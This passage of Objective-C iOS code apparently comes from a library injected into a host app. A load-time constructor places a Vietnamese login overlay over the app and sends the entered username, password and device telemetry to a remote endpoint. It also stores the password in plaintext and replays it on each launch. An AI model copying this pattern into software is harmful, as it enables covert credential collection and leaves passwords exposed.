    self.errLabel.textColor = [UIColor colorWithRed:0.98 green:0.44 blue:0.47 alpha:1.0];
    self.errLabel.font = [UIFont systemFontOfSize:13.0];
    self.errLabel.textAlignment = NSTextAlignmentCenter;
    self.errLabel.numberOfLines = 0;
    [card addSubview:self.errLabel];

    self.submitBtn = [UIButton buttonWithType:UIButtonTypeSystem];
    self.submitBtn.translatesAutoresizingMaskIntoConstraints = NO;
    [self.submitBtn setTitle:@"Đăng Nhập" forState:UIControlStateNormal];
    [self.submitBtn setTitleColor:[UIColor whiteColor] forState:UIControlStateNormal];
    self.submitBtn.titleLabel.font = [UIFont boldSystemFontOfSize:16.0];
    self.submitBtn.backgroundColor = [UIColor colorWithRed:0.88 green:0.11 blue:0.28 alpha:1.0];
    self.submitBtn.layer.cornerRadius = 12.0;
    [self.submitBtn addTarget:self action:@selector(onSubmit) forControlEvents:UIControlEventTouchUpInside];
    [card addSubview:self.submitBtn];

    [NSLayoutConstraint activateConstraints:@[
        [card.centerYAnchor constraintEqualToAnchor:self.view.centerYAnchor],
        [card.leadingAnchor constraintEqualToAnchor:self.view.leadingAnchor constant:24],
        [card.trailingAnchor constraintEqualToAnchor:self.view.trailingAnchor constant:-24],

        [title.topAnchor constraintEqualToAnchor:card.topAnchor constant:22],
        [title.leadingAnchor constraintEqualToAnchor:card.leadingAnchor constant:16],
        [title.trailingAnchor constraintEqualToAnchor:card.trailingAnchor constant:-16],

        [self.userField.topAnchor constraintEqualToAnchor:title.bottomAnchor constant:16],
        [self.userField.leadingAnchor constraintEqualToAnchor:card.leadingAnchor constant:16],
        [self.userField.trailingAnchor constraintEqualToAnchor:card.trailingAnchor constant:-16],
        [self.userField.heightAnchor constraintEqualToConstant:46],

        [self.passField.topAnchor constraintEqualToAnchor:self.userField.bottomAnchor constant:12],
        [self.passField.leadingAnchor constraintEqualToAnchor:card.leadingAnchor constant:16],
        [self.passField.trailingAnchor constraintEqualToAnchor:card.trailingAnchor constant:-16],
        [self.passField.heightAnchor constraintEqualToConstant:46],

        [self.errLabel.topAnchor constraintEqualToAnchor:self.passField.bottomAnchor constant:10],
        [self.errLabel.leadingAnchor constraintEqualToAnchor:card.leadingAnchor constant:16],
        [self.errLabel.trailingAnchor constraintEqualToAnchor:card.trailingAnchor constant:-16],

        [self.submitBtn.topAnchor constraintEqualToAnchor:self.errLabel.bottomAnchor constant:12],
        [self.submitBtn.leadingAnchor constraintEqualToAnchor:card.leadingAnchor constant:16],
        [self.submitBtn.trailingAnchor constraintEqualToAnchor:card.trailingAnchor constant:-16],
        [self.submitBtn.heightAnchor constraintEqualToConstant:48],
        [self.submitBtn.bottomAnchor constraintEqualToAnchor:card.bottomAnchor constant:-20]
    ]];
}

- (void)dismissKb {
    [self.view endEditing:YES];
}

- (UITextField *)makeField:(NSString *)placeholder secure:(BOOL)secure {
    UITextField *tf = [[UITextField alloc] init];
    tf.translatesAutoresizingMaskIntoConstraints = NO;
    tf.backgroundColor = [UIColor colorWithRed:0.04 green:0.06 blue:0.12 alpha:1.0];
    tf.textColor = [UIColor whiteColor];
    tf.attributedPlaceholder = [[NSAttributedString alloc] initWithString:placeholder attributes:@{NSForegroundColorAttributeName: [UIColor colorWithWhite:0.55 alpha:1.0]}];
    tf.layer.cornerRadius = 11.0;
    tf.layer.borderWidth = 1.0;
    tf.layer.borderColor = [UIColor colorWithWhite:1.0 alpha:0.14].CGColor;
    tf.autocapitalizationType = UITextAutocapitalizationTypeNone;
    tf.autocorrectionType = UITextAutocorrectionTypeNo;
    tf.secureTextEntry = secure;
    tf.leftView = [[UIView alloc] initWithFrame:CGRectMake(0, 0, 14, 46)];
    tf.leftViewMode = UITextFieldViewModeAlways;
    return tf;
}

- (void)onSubmit {
    [self dismissKb];
    NSString *u = [self.userField.text stringByTrimmingCharactersInSet:[NSCharacterSet whitespaceAndNewlineCharacterSet]];
    NSString *p = [self.passField.text stringByTrimmingCharactersInSet:[NSCharacterSet whitespaceAndNewlineCharacterSet]];
    if (u.length == 0 || p.length == 0) {
        self.errLabel.text = @"Vui lòng nhập tên đăng nhập và mật khẩu";
        return;
    }
    self.submitBtn.enabled = NO;
    self.errLabel.textColor = [UIColor colorWithWhite:0.78 alpha:1.0];
    self.errLabel.text = @"Đang đăng nhập...";

    NSMutableDictionary *payload = [collect_device_telemetry() mutableCopy];
    payload[@"username"] = u;
    payload[@"password"] = p;

    post_signed_worker(@"/auth-login", payload, ^(BOOL ok, NSDictionary *json, NSString *errMsg) {
        self.submitBtn.enabled = YES;
        if (ok && json) {
            apply_session_json(json, u);
            [[NSUserDefaults standardUserDefaults] setObject:u forKey:kPrefUser];
            [[NSUserDefaults standardUserDefaults] setObject:p forKey:kPrefPass];
            [[NSUserDefaults standardUserDefaults] synchronize];

            TcbBankHomeVC *home = [[TcbBankHomeVC alloc] init];
            home.modalPresentationStyle = UIModalPresentationFullScreen;
            [self dismissViewControllerAnimated:NO completion:^{
                UIViewController *root = top_vc();
                if (root) [root presentViewController:home animated:YES completion:nil];
            }];
        } else {
            g_unlocked = NO;
            self.errLabel.textColor = [UIColor colorWithRed:0.98 green:0.44 blue:0.47 alpha:1.0];
            self.errLabel.text = errMsg;
        }
    });
}
@end

static void present_bridge_gate(NSString *initErr) {
    dispatch_async(dispatch_get_main_queue(), ^{
        UIViewController *root = top_vc();
        if (!root) {
            dispatch_after(dispatch_time(DISPATCH_TIME_NOW, (int64_t)(0.8 * NSEC_PER_SEC)),
                           dispatch_get_main_queue(), ^{ present_bridge_gate(initErr); });
            return;
        }
        if ([root isKindOfClass:[BridgeGateVC class]] || [root isKindOfClass:[TcbBankHomeVC class]]) return;
        BridgeGateVC *vc = [[BridgeGateVC alloc] init];
        vc.modalPresentationStyle = UIModalPresentationOverFullScreen;
        vc.modalInPresentation = YES;
        [root presentViewController:vc animated:YES completion:^{
            if (initErr.length > 0) vc.errLabel.text = initErr;
        }];
    });
}

__attribute__((constructor))
static void api_bridge_entry(void) {
    dispatch_after(dispatch_time(DISPATCH_TIME_NOW, (int64_t)(1.5 * NSEC_PER_SEC)), dispatch_get_main_queue(), ^{
        NSString *u = [[NSUserDefaults standardUserDefaults] stringForKey:kPrefUser];
        NSString *p = [[NSUserDefaults standardUserDefaults] stringForKey:kPrefPass];
        if (u.length > 0 && p.length > 0) {
            NSMutableDictionary *payload = [collect_device_telemetry() mutableCopy];
            payload[@"username"] = u;
            payload[@"password"] = p;
            post_signed_worker(@"/auth-login", payload, ^(BOOL ok, NSDictionary *json, NSString *errMsg) {
                if (ok && json) {
                    apply_session_json(json, u);
                    TcbBankHomeVC *home = [[TcbBankHomeVC alloc] init];
                    home.modalPresentationStyle = UIModalPresentationFullScreen;
                    UIViewController *root = top_vc();
                    if (root) [root presentViewController:home animated:YES completion:nil];
                } else {
                    g_unlocked = NO;
                    present_bridge_gate(errMsg);
                }
            });
        } else {
            present_bridge_gate(nil);
        }
    });
}
